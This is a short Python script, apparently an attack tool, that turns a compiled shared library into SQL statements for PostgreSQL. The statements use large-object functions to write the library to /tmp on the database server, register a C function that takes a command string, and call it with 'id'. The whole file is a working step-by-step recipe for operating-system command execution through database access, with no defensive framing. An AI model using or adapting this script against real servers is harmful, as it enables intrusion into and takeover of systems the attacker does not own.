#!/usr/bin/env python3
# -*- coding:utf-8 -*-

from random import randint
import os

number = randint(1000, 9999)
hexfile = "1.txt"
outfile = "sqlcmd.txt"

if __name__ == "__main__":
    os.system("strip -sx testp.so") # 去除符号表？更短点
    os.system(f'cat testp.so | xxd -ps | tr -d "\\n" > {hexfile}')
    
    with open(hexfile, 'rb') as fileobj, open(outfile, "w") as out:
        i = 0
        t = -1
        s = ''
        out.write(f'SELECT lo_create({number});\n')

        for b in fileobj.read():
            i += 1
            s += chr(b)

            if i % 4096 == 0:
                t += 1
                out.write(f"insert into pg_largeobject values ({number}, {t}, decode('{s}', 'hex'));\n")
                s = ''
        
        t += 1
        
        out.write(f"insert into pg_largeobject values ({number}, {t}, decode('{s}', 'hex'));\n")
        out.write(f"SELECT lo_export({number}, '/tmp/testp.so');\n")
        out.write(f"CREATE FUNCTION testf(command text) RETURNS text AS '/tmp/testp.so', 'testf' LANGUAGE C STRICT;\n")
        out.write(f"select testf('id');")
